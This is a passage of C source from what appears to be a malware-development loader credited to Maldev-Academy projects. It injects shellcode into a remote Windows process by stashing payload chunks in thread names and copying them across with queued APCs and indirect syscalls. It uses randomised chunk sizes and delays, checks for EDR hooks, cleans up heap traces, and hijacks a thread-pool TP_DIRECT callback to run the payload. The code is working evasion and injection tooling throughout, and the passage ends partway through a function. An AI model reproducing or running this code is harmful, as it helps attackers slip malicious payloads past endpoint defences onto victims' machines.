    if (hChildProcess)
    {
        INITIALIZE_SYSCALL(g_Syscalls.ntClose);
        (VOID)INVOKE_SYSCALL(hChildProcess);
    }
    if (hChildThread)
    {
        INITIALIZE_SYSCALL(g_Syscalls.ntClose);
        (VOID)INVOKE_SYSCALL(hChildThread);
    }

    return bResult;
}

#pragma endregion   // Process Creation

// ==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==
// ==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==
// The following function is from
// https://github.com/Maldev-Academy/WhisperHijack

#pragma region TNC Delivery

static BOOL WriteMemoryViaThreadNameApc(IN HANDLE hProcess, IN HANDLE hThread, IN PVOID pAllocatedAddress, IN PBYTE pShellcodeBuffer, IN ULONG uShellcodeSize, IN BOOL bExecuteShellcode, OUT PBOOL pbKeepRegion)
{
    NTSTATUS                    ntStatus            = STATUS_SUCCESS;
#ifdef PEB_SCRATCH_SLOT_OFFSET
    PROCESS_BASIC_INFORMATION   ProcessBasicInfo    = { 0 };
#else
    THREAD_BASIC_INFORMATION    ThreadBasicInfo     = { 0 };
#endif
    OBJECT_ATTRIBUTES           ObjAttr             = { 0 };
    LARGE_INTEGER               liTimeout           = { 0 };
    UNICODE_STRING              usName              = { 0 };
    UNICODE_STRING              usEmpty             = { 0 };
    PBYTE                       pPadding            = NULL;
    PVOID                       pScratchSlot        = NULL,
                                pHeapInTgt          = NULL,
                                pRtlFreeHeapTgt     = NULL;
    HANDLE                      hLocalEvent         = NULL,
                                hRemoteEvent        = NULL,
                                hTargetHeap         = NULL;
    SIZE_T                      cbBytesIO           = 0x00;
    ULONG                       uOffset             = 0x00,
                                uChunks             = 0x00,
                                uApcs               = 0x00,
                                uRetLen             = 0x00;
    BOOL                        bResult             = FALSE;
    BOOL                        bCopyPending        = FALSE;         // a copy APC may still be queued in the target thread
    BOOL                        bEventApcQueued     = FALSE;         // an NtSetEvent(hRemoteEvent) APC may still be queued there

    if (!hProcess || !hThread || !pAllocatedAddress || !pShellcodeBuffer || !uShellcodeSize || !pbKeepRegion)
        return FALSE;

    *pbKeepRegion = FALSE;


#ifdef PEB_SCRATCH_SLOT_OFFSET

    // GetThreadDescription writes its heap-allocated name buffer pointer into a caller-supplied PWSTR*, 
    // so we need somewhere inside the target that is a known fixed address we can compute without a prior cross-process write,
    // Also, should never be touched by the OS or the target process itself.
    // The chosen PEB field (see OPTION 1/2 in Common.h) fits these requirements. The PEB base comes from
    // NtQueryInformationProcess(ProcessBasicInformation). The APC drops the heap pointer there, we 
    // read it back with NtReadVirtualMemory, then queue the RtlMoveMemory APC that copies from that 
    // heap address to pAllocatedAddress.
    INITIALIZE_SYSCALL(g_Syscalls.ntQueryInformationProcess);
    ntStatus = (NTSTATUS)INVOKE_SYSCALL(hProcess, (ULONG_PTR)ProcessBasicInformation, &ProcessBasicInfo, (ULONG_PTR)sizeof(ProcessBasicInfo), &uRetLen);
    if (!NT_SUCCESS(ntStatus) || !ProcessBasicInfo.PebBaseAddress)
    {
        DBG("[!] NtQueryInformationProcess Failed With Error: 0x%.8X", (UINT)(ntStatus));
        return FALSE;
    }

    pScratchSlot = (PVOID)((ULONG_PTR)ProcessBasicInfo.PebBaseAddress + PEB_SCRATCH_SLOT_OFFSET);

    DBG("[i] Target Scratch Slot: 0x%p (PEB Base: 0x%p)", pScratchSlot, ProcessBasicInfo.PebBaseAddress);

    //
    // GetThreadDescription leaves every chunk's copy allocated on the target's process heap. Resolve
    // ntdll!RtlFreeHeap *inside the target* so an APC can free each copy once it has been moved into
    // place: the heap is PEB.ProcessHeap, and the second in-load-order loader entry is always ntdll.
    // The first 8 bytes are cross-checked against our own ntdll (wrong entry, or a hooked EDR ntdll):
    // a mismatch only skips the cleanup, never the injection.
    //
    {
        ULONGLONG   ullValue = 0;

        if (ReadRemoteQword(hProcess, (PVOID)((ULONG_PTR)ProcessBasicInfo.PebBaseAddress + offsetof(PEB, ProcessHeap)), &ullValue))
            hTargetHeap = (HANDLE)(ULONG_PTR)ullValue;

        if (ReadRemoteQword(hProcess, (PVOID)((ULONG_PTR)ProcessBasicInfo.PebBaseAddress + offsetof(PEB, Ldr)), &ullValue) &&
            ReadRemoteQword(hProcess, (PVOID)(ullValue + offsetof(PEB_LDR_DATA, InLoadOrderModuleList)), &ullValue) &&      // image entry
            ReadRemoteQword(hProcess, (PVOID)ullValue, &ullValue) &&                                                          // ntdll entry
            ReadRemoteQword(hProcess,
                (PVOID)(ullValue - offsetof(LDR_DATA_TABLE_ENTRY, InLoadOrderLinks) + offsetof(LDR_DATA_TABLE_ENTRY, DllBase)),
                &ullValue))
        {
            pRtlFreeHeapTgt = (PVOID)(ullValue + ((ULONG_PTR)g_WinAPIs.pRtlFreeHeap - (ULONG_PTR)GetModuleHandleH(WLH_NTDLLDLL)));
        }

        if (pRtlFreeHeapTgt)
        {
            ULONGLONG   ullPrologue = 0;
            SIZE_T      cbRead      = 0;

            INITIALIZE_SYSCALL(g_Syscalls.ntReadVirtualMemory);
            ntStatus = (NTSTATUS)INVOKE_SYSCALL(hProcess, pRtlFreeHeapTgt, &ullPrologue, sizeof(ullPrologue), &cbRead);
            if (!NT_SUCCESS(ntStatus) || ullPrologue != *(ULONGLONG*)g_WinAPIs.pRtlFreeHeap)
            {
                DBG("[i] RtlFreeHeap Cross-Check Failed - Skipping In-Target Heap Cleanup");
                pRtlFreeHeapTgt = NULL;
            }
        }
    }

#else
    
    // GetThreadDescription writes its heap-allocated name buffer pointer into a caller-supplied PWSTR*, 
    // so we need somewhere inside the target that is a known fixed address we can compute without a prior cross-process write,
    // Also, should never be touched by the OS or the target process itself.
    // TEB.TlsSlots[63] fits these requirements. The TEB base comes from NtQueryInformationThread
    // (ThreadBasicInformation). TLS slots are 8 bytes each on x64, and TlsAlloc hands out slots
    // bottom-up starting at 0, so slot 63 is almost never claimed. The APC drops the heap pointer 
    // there, we read it back with NtReadVirtualMemory, then queue the RtlMoveMemory APC that copies 
    // from that heap address to pAllocatedAddress.
    INITIALIZE_SYSCALL(g_Syscalls.ntQueryInformationThread);
    ntStatus = (NTSTATUS)INVOKE_SYSCALL(hThread, (ULONG_PTR)ThreadBasicInformation, &ThreadBasicInfo, (ULONG_PTR)sizeof(ThreadBasicInfo), &uRetLen);
    if (!NT_SUCCESS(ntStatus) || !ThreadBasicInfo.TebBaseAddress)
    {
        DBG("[!] NtQueryInformationThread Failed With Error: 0x%.8X", ntStatus);
        return FALSE;
    }
    
    pScratchSlot = (PVOID)((ULONG_PTR)ThreadBasicInfo.TebBaseAddress + TEB_SCRATCH_SLOT_OFFSET);
    
    DBG("[i] Target Scratch Slot: 0x%p (TEB Base: 0x%p, TlsSlots[%d])", pScratchSlot, ThreadBasicInfo.TebBaseAddress, TEB_SCRATCH_SLOT_IDX);

#endif

    // We need a cross-process signal so the Writer knows exactly when the heap pointer has
    // landed in the scratch slot. Therefore we call NtCreateEvent to create us a local event, then
    // NtDuplicateObject mirrors it into the target so an in-target NtSetEvent APC can signal 
    // through the dup'd handle. SynchronizationEvent (auto-reset) means each wait auto-clears, 
    // so we don't need an NtResetEvent call between chunks.
    // When the Writer blocks on NtWaitForSingleObject(hLocalEvent) and the in-target APC chain
    // fires NtSetEvent as its final step, our wait returns and we can safely NtReadVirtualMemory
    // the scratch slot. The heap pointer is then guaranteed to be there by FIFO APC ordering.
    InitializeObjectAttributes(&ObjAttr, NULL, 0, NULL, NULL);

    INITIALIZE_SYSCALL(g_Syscalls.ntCreateEvent);
    ntStatus = (NTSTATUS)INVOKE_SYSCALL(&hLocalEvent, EVENT_ALL_ACCESS, &ObjAttr, (ULONG_PTR)SynchronizationEvent, (ULONG_PTR)FALSE);
    if (!NT_SUCCESS(ntStatus))
    {
        DBG("[!] NtCreateEvent Failed With Error: 0x%.8X", (UINT)(ntStatus));
        return FALSE;
    }
   
    DBG("[i] Local Sync Event Created: 0x%p", hLocalEvent);

    // Duplicate into the target so the target-side NtSetEvent APC has a valid handle.
    INITIALIZE_SYSCALL(g_Syscalls.ntDuplicateObject);
    ntStatus = (NTSTATUS)INVOKE_SYSCALL(
        NtCurrentProcess(),                                                 // SourceProcessHandle
        hLocalEvent,                                                        // SourceHandle
        hProcess,                                                           // TargetProcessHandle
        &hRemoteEvent,                                                      // TargetHandle 
        EVENT_ALL_ACCESS,                                                   // DesiredAccess
        (ULONG_PTR)0,                                                       // HandleAttributes
        (ULONG_PTR)0                                                        // Options 
    );
    if (!NT_SUCCESS(ntStatus))
    {
        DBG("[!] NtDuplicateObject Failed With Error: 0x%.8X", (UINT)(ntStatus));
        goto _END_OF_FUNC;
    }

    DBG("[i] Event Handle Duplicated Into Target: 0x%p", hRemoteEvent);

    // One zeroed buffer for the whole run. Per chunk it is refilled with 'A' (so the WCHAR scan in
    // WlInitUnicodeString sees the full length), terminated, then overwritten with the chunk bytes; it
    // holds the last chunk copy until teardown, where WlFreeLocal wipes it.
    if (!(pPadding = (PBYTE)WlAllocLocal(MAX_THREAD_NAME_LEN + sizeof(WCHAR))))
    {
        DBG("[!] WlAllocLocal Failed");
        goto _END_OF_FUNC;
    }

    //
    // Per-chunk chain:
    //
    //   1.             NtSetInformationThread(ThreadName)          : Stash chunk in ETHREAD->ThreadName
    //   2. (APC #1)    [RtlFillMemory(scratch, 8, 0)]              : Zero slot inside target (no cross-proc write)
    //   3. (APC #2)    [GetThreadDescription(-2, scratch)]         : Target heap-allocates, writes ptr to slot
    //   4. (APC #3)    [NtSetEvent(hRemoteEvent)]                  : Signal Writer from inside target
    //   5. (OPTIONAL)  NtAlertThread                               : Drain APCs #1-#3 
    //   6.             NtWaitForSingleObject(hLocalEvent)          : Block until APC #3 fires
    //   7.             NtReadVirtualMemory(scratch)                : Pull heap pointer back to Writer
    //   8. (APC #4)    [RtlMoveMemory(dst, heapPtr, len)]          : Copy heap stash to final destination
    //   9. (APC #5)    [RtlFreeHeap(targetHeap, 0, heapPtr)]       : Free the target-side copy
    //   10.            NtAlertThread                               : Drain APCs #4-#5 before next iteration
    //
    // After the last chunk one more NtSetEvent APC and wait (APCs are FIFO) confirms that its copy and free APCs
    // have run: the region is complete when the Writer returns, before the Flipper makes it non-writable.
    //
    while (uOffset < uShellcodeSize)
    {
        ULONG uRemaining = uShellcodeSize - uOffset;
        ULONG uChunk     = (uRemaining < MAX_THREAD_NAME_LEN) ? uRemaining : MAX_THREAD_NAME_LEN;

#if WL_CHUNK_RANDOM
        // Random chunk length (>= WL_CHUNK_MIN), forced even: the kernel copies Length rounded up to a whole WCHAR
        if (uChunk > 2 * WL_CHUNK_MIN)
        {
            uChunk = WL_CHUNK_MIN + (WlRand32() % (uChunk - WL_CHUNK_MIN + 1));
            uChunk &= ~1UL;
        }
#endif

        // Stash chunk as the thread's name.
        // WlInitUnicodeString sets Length by scanning for L'\0', 
        // so raw shellcode would truncate at the first null byte. Seed Length with an
        // 'A'-filled buffer of the right size, then overwrite Buffer with the real (null-containing)
        // bytes before the syscall copies them into the kernel pool.
        RtlFillMemory(pPadding, uChunk, 'A');
        *(WCHAR*)(pPadding + uChunk) = L'\0';            // the buffer is reused: stop the scan at this chunk's end
        WlInitUnicodeString(&usName, (PCWSTR)pPadding);
        RtlCopyMemory(usName.Buffer, &pShellcodeBuffer[uOffset], uChunk);

        // Run NtSetInformationThread(ThreadNameInformation)
        INITIALIZE_SYSCALL(g_Syscalls.ntSetInformationThread);
        ntStatus = (NTSTATUS)INVOKE_SYSCALL(hThread, (ULONG_PTR)ThreadNameInformation, &usName, (ULONG_PTR)sizeof(UNICODE_STRING));
        if (!NT_SUCCESS(ntStatus))
        {
            DBG("[!] NtSetInformationThread [Chunk @ %lu] Failed With Error: 0x%.8X", uOffset, (UINT)(ntStatus));
            goto _END_OF_FUNC;
        }

        // APC #1: 
        // RtlFillMemory zeroes the scratch slot in-target, clearing any stale heap pointer from the previous chunk.
        // NtQueueApcThread Running RtlFillMemory(pScratchSlot, sizeof(PVOID), 0x00);
        INITIALIZE_SYSCALL(g_Syscalls.ntQueueApcThread);
        ntStatus = (NTSTATUS)INVOKE_SYSCALL(hThread, g_WinAPIs.pRtlFillMemory,
            pScratchSlot,                                                   // Destination
            (PVOID)(ULONG_PTR)sizeof(PVOID),                                // Length 
            (PVOID)0x00                                                     // Fill byte
        );
        if (!NT_SUCCESS(ntStatus))
        {
            DBG("[!] NtQueueApcThread [RtlFillMemory @ %lu] Failed With Error: 0x%.8X", uOffset, (UINT)(ntStatus));
            goto _END_OF_FUNC;
        }

        // APC #2: GetThreadDescription reads thread name, heap-allocates in the target, 
        // and writes the heap pointer into our scratch slot.
        // 
        // NtQueueApcThread Running GetThreadDescription(NtCurrentThread(), pScratchSlot);
        pHeapInTgt = NULL;
        INITIALIZE_SYSCALL(g_Syscalls.ntQueueApcThread);
        ntStatus = (NTSTATUS)INVOKE_SYSCALL(hThread, g_WinAPIs.pGetThreadDescription,
            (PVOID)NtCurrentThread(),                                       // -2, always valid in target
            pScratchSlot,                                                   // PWSTR* receiver
            NULL
        );
        if (!NT_SUCCESS(ntStatus))
        {
            DBG("[!] NtQueueApcThread [GetThreadDescription @ %lu] Failed With Error: 0x%.8X", uOffset, (UINT)(ntStatus));
            goto _END_OF_FUNC;
        }

        // APC #3: NtSetEvent signals hRemoteEvent in-target. FIFO ordering guarantees this fires
        // after #1 and #2, so when the Writer's NtWaitForSingleObject returns, the heap pointer
        // is in the scratch slot and ready to be read.
        // 
        // NtQueueApcThread Running NtSetEvent(hRemoteEvent);
        INITIALIZE_SYSCALL(g_Syscalls.ntQueueApcThread);
        ntStatus = (NTSTATUS)INVOKE_SYSCALL(hThread, g_WinAPIs.pNtSetEvent,
            hRemoteEvent,                                                   // Event handle (valid in target)
            NULL,                                                           // PreviousState (ignored)
            NULL
        );
        if (!NT_SUCCESS(ntStatus))
        {
            DBG("[!] NtQueueApcThread [NtSetEvent @ %lu] Failed With Error: 0x%.8X", uOffset, (UINT)(ntStatus));
            goto _END_OF_FUNC;
        }

        uApcs += 3;
        bEventApcQueued = TRUE;                                                 // APC #3 carries hRemoteEvent

        /*
        // Drain APCs #1-#3. NtAlertThread wakes the target's alertable wait with STATUS_ALERTED,
        // forcing the queued user-mode APCs to run in before the wait returns.
        INITIALIZE_SYSCALL(g_Syscalls.ntAlertThread);
        ntStatus = (NTSTATUS)INVOKE_SYSCALL(hThread);
        if (!NT_SUCCESS(ntStatus))
        {
            DBG("[!] NtAlertThread Failed With Error: 0x%.8X", ntStatus);
            goto _END_OF_FUNC;
        }
        */

        // Block on the event, wakes when APC #3 fires inside target
        liTimeout.QuadPart = -((LONGLONG)TNC_WAIT_TIMEOUT_MS * 10000LL);

        INITIALIZE_SYSCALL(g_Syscalls.ntWaitForSingleObject);
        ntStatus = (NTSTATUS)INVOKE_SYSCALL(hLocalEvent, (ULONG_PTR)FALSE, &liTimeout);
        if (ntStatus == STATUS_TIMEOUT)
        {
            DBG("[!] NtWaitForSingleObject Timed Out [@ Offset %lu]. Target Thread Didn't Drain APCs in %ums", uOffset, TNC_WAIT_TIMEOUT_MS);
            goto _END_OF_FUNC;
        }
        if (!NT_SUCCESS(ntStatus))
        {
            DBG("[!] NtWaitForSingleObject Failed With Error: 0x%.8X", (UINT)(ntStatus));
            goto _END_OF_FUNC;
        }

        // FIFO: the previous chunk's copy and free APCs ran before this event
        bCopyPending = FALSE;
        bEventApcQueued = FALSE;                                                // the event fired, so APC #3 has run

        // Read the scratch slot, heap pointer is guaranteed to be there now
        INITIALIZE_SYSCALL(g_Syscalls.ntReadVirtualMemory);
        ntStatus = (NTSTATUS)INVOKE_SYSCALL(hProcess, pScratchSlot, &pHeapInTgt, (ULONG_PTR)sizeof(PVOID), &cbBytesIO);
        if (!NT_SUCCESS(ntStatus))
        {
            DBG("[!] NtReadVirtualMemory [@ Offset %lu] Failed With Error: 0x%.8X", uOffset, (UINT)(ntStatus));
            goto _END_OF_FUNC;
        }

        if (!pHeapInTgt)
        {
            DBG("[!] No Heap Pointer In The Target's Scratch Slot [@ Offset %lu]", uOffset);     // GetThreadDescription left nothing
            goto _END_OF_FUNC;
        }

        // APC #4: RtlMoveMemory copies the chunk from the target heap buffer (where
        // GetThreadDescription stashed it) to its final home at pAllocatedAddress + uOffset.
        // This is the only step that actually writes the payload to its destination region.
        //
        // NtQueueApcThread Running RtlMoveMemory((ULONG_PTR)pAllocatedAddress + uOffset, pHeapInTgt, uChunk);
        INITIALIZE_SYSCALL(g_Syscalls.ntQueueApcThread);
        ntStatus = (NTSTATUS)INVOKE_SYSCALL(hThread, g_WinAPIs.pRtlMoveMemory,
            (PVOID)((ULONG_PTR)pAllocatedAddress + uOffset),                // Destination
            pHeapInTgt,                                                     // Source
            (PVOID)(ULONG_PTR)uChunk                                        // Length
        );
        if (!NT_SUCCESS(ntStatus))
        {
            DBG("[!] NtQueueApcThread [RtlMoveMemory @ %lu] Failed With Error: 0x%.8X", uOffset, (UINT)(ntStatus));
            goto _END_OF_FUNC;
        }

        uApcs++;
        bCopyPending = TRUE;

        // APC #5: RtlFreeHeap(hTargetHeap, 0, pHeapInTgt) frees the copy GetThreadDescription allocated in the
        // target (in-target heap residue). FIFO ordering runs it after the RtlMoveMemory above.
        if (pRtlFreeHeapTgt && hTargetHeap)
        {
            INITIALIZE_SYSCALL(g_Syscalls.ntQueueApcThread);
            ntStatus = (NTSTATUS)INVOKE_SYSCALL(hThread, pRtlFreeHeapTgt,
                hTargetHeap,                                                   // HeapHandle
                (PVOID)0,                                                      // Flags
                pHeapInTgt                                                     // BaseAddress
            );
            if (NT_SUCCESS(ntStatus))
                uApcs++;
            else
                DBG("[!] NtQueueApcThread [RtlFreeHeap @ %lu] Failed With Error: 0x%.8X", uOffset, (UINT)(ntStatus));
        }

        // Drain APCs #4-#5 before the next iteration overwrites the thread name
        INITIALIZE_SYSCALL(g_Syscalls.ntAlertThread);
        (VOID)INVOKE_SYSCALL(hThread);

#if WL_CHUNK_DELAY_MS_MAX
        (VOID)WlDelayMs(WL_CHUNK_DELAY_MS_MIN, WL_CHUNK_DELAY_MS_MAX);
#endif
#if WL_SLEEP_BASE_MS
        if (uChunks && !(uChunks & 15))                     // --sleep-base: a pause after every 16th chunk
            (VOID)WlSleepJitter();
#endif

        uChunks++;
        uOffset += uChunk;
    }

    // The copy and free APCs of the last chunk are only queued so far: one more NtSetEvent APC follows them
    // (FIFO), and the wait on it ends when they have run
    INITIALIZE_SYSCALL(g_Syscalls.ntQueueApcThread);
    ntStatus = (NTSTATUS)INVOKE_SYSCALL(hThread, g_WinAPIs.pNtSetEvent, hRemoteEvent, NULL, NULL);
    if (!NT_SUCCESS(ntStatus))
    {
        DBG("[!] NtQueueApcThread [Final NtSetEvent] Failed With Error: 0x%.8X", (UINT)(ntStatus));
        goto _END_OF_FUNC;
    }
    bEventApcQueued = TRUE;

    liTimeout.QuadPart = -((LONGLONG)TNC_WAIT_TIMEOUT_MS * 10000LL);
    INITIALIZE_SYSCALL(g_Syscalls.ntWaitForSingleObject);
    ntStatus = (NTSTATUS)INVOKE_SYSCALL(hLocalEvent, (ULONG_PTR)FALSE, &liTimeout);
    if (ntStatus == STATUS_TIMEOUT)
    {
        DBG("[!] NtWaitForSingleObject Timed Out [Final Chunk]. Target Thread Didn't Drain APCs in %ums", TNC_WAIT_TIMEOUT_MS);
        goto _END_OF_FUNC;
    }
    if (!NT_SUCCESS(ntStatus))
    {
        DBG("[!] NtWaitForSingleObject Failed With Error: 0x%.8X", (UINT)(ntStatus));
        goto _END_OF_FUNC;
    }

    bCopyPending = FALSE;
    bEventApcQueued = FALSE;

    DBG("[*] All Chunks Written: %lu Bytes In %lu Chunks @ 0x%p (%lu APCs Dispatched)", uShellcodeSize, uChunks, pAllocatedAddress, uApcs);

    bResult = TRUE;

    // Execute the shellcode (Optional)
    // In this project, this is never used
    if (bExecuteShellcode)
    {
        INITIALIZE_SYSCALL(g_Syscalls.ntQueueApcThread);
        ntStatus = (NTSTATUS)INVOKE_SYSCALL(hThread, pAllocatedAddress, NULL, NULL, NULL);
        if (!NT_SUCCESS(ntStatus))
        {
            DBG("[!] NtQueueApcThread Failed With Error: 0x%.8X", (UINT)(ntStatus));
            bResult = FALSE;
            goto _END_OF_FUNC;
        }

        INITIALIZE_SYSCALL(g_Syscalls.ntAlertThread);
        (VOID)INVOKE_SYSCALL(hThread);

        DBG("[*] Execution APC Queued At 0x%p", pAllocatedAddress);
    }

_END_OF_FUNC:
    // Every exit: no chunk stays the thread's name, and the target's event handle is closed - unless an NtSetEvent APC
    // that carries it is still queued: closed then, its late delivery would signal whatever the target has since
    // opened at that handle value
    INITIALIZE_SYSCALL(g_Syscalls.ntSetInformationThread);
    (VOID)INVOKE_SYSCALL(hThread, (ULONG_PTR)ThreadNameInformation, &usEmpty, (ULONG_PTR)sizeof(UNICODE_STRING));

    if (hRemoteEvent && !bEventApcQueued)
    {
        INITIALIZE_SYSCALL(g_Syscalls.ntDuplicateObject);
        (VOID)INVOKE_SYSCALL(hProcess, hRemoteEvent, NULL, NULL, (ULONG_PTR)0, (ULONG_PTR)0, (ULONG_PTR)WL_DUPLICATE_CLOSE_SOURCE);
    }

    if (pPadding)
        WlFreeLocal(pPadding, MAX_THREAD_NAME_LEN + sizeof(WCHAR));      // wipes the last chunk copy

    if (hLocalEvent)
    {
        INITIALIZE_SYSCALL(g_Syscalls.ntClose);
        (VOID)INVOKE_SYSCALL(hLocalEvent);
    }

    *pbKeepRegion = bCopyPending;
    return bResult;
}

#pragma endregion   // TNC Delivery

// ==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==
// ==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==
// The following functions are from
// https://github.com/Maldev-Academy/TpDirectCallbackHijack

#pragma region TP_DIRECT.Callback Hijack

//
// Restore stub, emitted per-run from the generated template (g_RestoreStubTemplate: whispergen.py mutates
// the register choice, padding and slot offsets per build). It is parameterized by:
//   (1) the ORIGINAL VALUE of TP_DIRECT.Callback (seeded into the data slot at WL_STUB_DATA_OFFSET,
//       fetched at runtime through a RIP-relative lea/mov)
//   (2) the ABSOLUTE ADDRESS of &TP_DIRECT.Callback (baked as the imm64 of a "mov rB, imm64" at WL_STUB_IMM64_OFFSET)
//
// The stub does NOT depend on what any register holds at entry - works
// identically for TP_IO / TP_ALPC / TP_JOB regardless of the dispatch
// chain's ABI (every register it touches is pushed and popped):
//
//   [WL_STUB_DATA_OFFSET]   Data slot: original TP_DIRECT.Callback value (patched by EmitRestoreStub)
//   [WL_STUB_ENTRY_OFFSET]  push rA ; push rB
//                          lea rA, [rip + d32]   (or mov rA, [rip + d32]) ; [mov rA, [rA]]   ; rA = original Callback
//                          mov rB, imm64                                            ; rB = &TP_DIRECT.Callback (patched)
//                          mov [rB], rA                                             ; *(&TP_DIRECT.Callback) = original
//                          pop rB ; pop rA
//   [WL_STUB_SIZE]          (payload falls through here)
//
// With --no-stub-mutate the layout is the original fixed one (rax/rcx, lea, 0x23 bytes).
//
//
// Fill the wrapped buffer's stub area from the template, patching the two
// runtime-dependent slots: the original Callback value (data slot) and the
// absolute VA of &TP_DIRECT.Callback (imm64).
//
static VOID EmitRestoreStub(OUT PBYTE pStub, IN PVOID pOriginalCallback, IN PVOID pTpDirectCallbackVA)
{
    RtlCopyMemory(pStub, g_RestoreStubTemplate, WL_STUB_SIZE);

    *(ULONGLONG*)(pStub + WL_STUB_DATA_OFFSET)  = (ULONGLONG)(ULONG_PTR)pOriginalCallback;
    *(ULONGLONG*)(pStub + WL_STUB_IMM64_OFFSET) = (ULONGLONG)(ULONG_PTR)pTpDirectCallbackVA;
}

//
// Queue the restore APC on the target thread, behind every APC it still holds: the stub's data slot holds the
// original Callback value, and the same thread copies it back. Then alert the thread so that both are delivered.
//
static VOID QueueRestoreCallbackApc(IN PVOID pAllocatedAddress)
{
    NTSTATUS    ntStatus    = STATUS_SUCCESS;

    INITIALIZE_SYSCALL(g_Syscalls.ntQueueApcThread);
    ntStatus = (NTSTATUS)INVOKE_SYSCALL(g_tpInjectTarget.hThread, g_WinAPIs.pRtlMoveMemory,
        g_tpInjectTarget.pTpDirectCallbackVA,                                   // Destination
        (PVOID)((ULONG_PTR)pAllocatedAddress + WL_STUB_DATA_OFFSET),            // Source: the original Callback value
        (PVOID)(ULONG_PTR)sizeof(ULONG_PTR)                                     // Length
    );
    if (NT_SUCCESS(ntStatus))
    {
        INITIALIZE_SYSCALL(g_Syscalls.ntAlertThread);
        (VOID)INVOKE_SYSCALL(g_tpInjectTarget.hThread);
    }
}

//
// Flipper's job:
//
//   1. Flip the payload region from PAGE_READWRITE to PAGE_EXECUTE_READ
//      via NtProtectVirtualMemory (RW -> RX, the JIT/OS-loader pattern). The loader never creates or
//      executes from RWX memory. First of all: nothing may point into the region before it is executable,
//      and a failed flip leaves nothing armed behind.
//
//   2. Queue an in-target RtlMoveMemory APC that copies the pre-planted
//      Callback value from (pAllocatedAddress + cbSize - 8) into
//      g_tpInjectTarget.pTpDirectCallbackVA.
//
//   3. NtAlertThread drains the queued APC through the target's alertable
//      wait (NtWaitForWorkViaWorkerFactory), and TP_DIRECT.Callback is read
//      back until it holds the restore stub's entry: a completion packet is never fired while the
//      original Callback is still in place.
//
//   4. NtSetIoCompletion fires one packet on the stolen IoCompletion handle
//      with KeyContext = &TP_DIRECT. The parked pool worker dequeues, reads
//      TP_DIRECT.Callback (now = restore stub entry), and calls it.
//
// At step 4, the restore stub puts the original Callback value back into
// TP_DIRECT.Callback and falls through into the user payload. The payload's
// final 'ret' lands back in TppWorkerThread's dispatch loop, and the thread
// re-enters its wait.
//
// *pbKeepRegion is TRUE when something in the target still refers to the region (a delivered patch, or a
// patch APC that could not be taken back): the caller must not release it then.
//
static BOOL HijackTpDirectCallback(IN PVOID pAllocatedAddress, IN SIZE_T cbSize, OUT PBOOL pbKeepRegion)
{
    NTSTATUS    ntStatus    = STATUS_SUCCESS;
    PVOID       pFlipAddr   = pAllocatedAddress;
    SIZE_T      cbFlipSize  = cbSize;
    ULONG       uOldProt    = 0x00;
    ULONGLONG   ullCallback = 0;
    BOOL        bPatched    = FALSE;

    if (!g_tpInjectTarget.hProcess || !g_tpInjectTarget.hThread || !g_tpInjectTarget.hIoCompletion ||
        !g_tpInjectTarget.pTpDirectVA || !g_tpInjectTarget.pTpDirectCallbackVA ||
        !pAllocatedAddress || !cbSize || !pbKeepRegion)
        return FALSE;

    *pbKeepRegion = FALSE;

    // The object was found a moment ago: its Callback must still be the one the restore stub puts back
    if (!ReadRemoteQword(g_tpInjectTarget.hProcess, g_tpInjectTarget.pTpDirectCallbackVA, &ullCallback) ||
        ullCallback != (ULONGLONG)(ULONG_PTR)g_tpInjectTarget.pOriginalCallback)
    {
        DBG("[!] TP_DIRECT.Callback Is No Longer The Original One - The Object Changed Or Went Away");
        return FALSE;
    }

    //
    // (1) Flip the payload region to RX. The restore stub + payload both execute from here.
    //
    INITIALIZE_SYSCALL(g_Syscalls.ntProtectVirtualMemory);
    ntStatus = (NTSTATUS)INVOKE_SYSCALL(g_tpInjectTarget.hProcess, &pFlipAddr, &cbFlipSize, PAGE_EXECUTE_READ, &uOldProt);
    if (!NT_SUCCESS(ntStatus))
    {
        DBG("[!] NtProtectVirtualMemory Failed With Error: 0x%.8X", (UINT)(ntStatus));
        return FALSE;
    }

    DBG("[+] Flipped Protection From 0x%X to RX", (UINT)(uOldProt));

    //
    // (2) Queue the Callback-patch APC.
    //
    //     Target-side effect: RtlMoveMemory(g_tpInjectTarget.pTpDirectCallbackVA,
    //                                       pAllocatedAddress + cbSize - 8,
    //                                       8);
    //
    //     Source bytes were planted at the tail of the local wrapped buffer
    //     by the Writer before TNC delivery.
    //
    INITIALIZE_SYSCALL(g_Syscalls.ntQueueApcThread);
    ntStatus = (NTSTATUS)INVOKE_SYSCALL(g_tpInjectTarget.hThread, g_WinAPIs.pRtlMoveMemory,
        g_tpInjectTarget.pTpDirectCallbackVA,                                   // Destination
        (PVOID)((ULONG_PTR)pAllocatedAddress + cbSize - sizeof(ULONG_PTR)),     // Source (shellcode-entry ptr)
        (PVOID)(ULONG_PTR)sizeof(ULONG_PTR)                                     // Length
    );
    if (!NT_SUCCESS(ntStatus))
    {
        DBG("[!] NtQueueApcThread Failed With Error: 0x%.8X", (UINT)(ntStatus));
        return FALSE;
    }

    DBG("[+] Patch APC Queued: &TP_DIRECT.Callback=0x%p <- *(0x%p)",
        g_tpInjectTarget.pTpDirectCallbackVA,
        (PVOID)((ULONG_PTR)pAllocatedAddress + cbSize - sizeof(ULONG_PTR)));

    //
    // (3) NtAlertThread drains the patch APC. The alertable wait returns with
    //     STATUS_ALERTED, APCs drain, then TppWorkerThread loops back into
    //     NtWaitForWorkViaWorkerFactory. Then the field is read back until it
    //     holds the restore stub's entry: the packet below is fired only on proof.
    //
    INITIALIZE_SYSCALL(g_Syscalls.ntAlertThread);
    ntStatus = (NTSTATUS)INVOKE_SYSCALL(g_tpInjectTarget.hThread);
    if (!NT_SUCCESS(ntStatus))
        DBG("[!] NtAlertThread Failed With Error: 0x%.8X", (UINT)(ntStatus));

    for (ULONG uTry = 0; uTry <= TNC_WAIT_TIMEOUT_MS / 25; uTry++)
    {
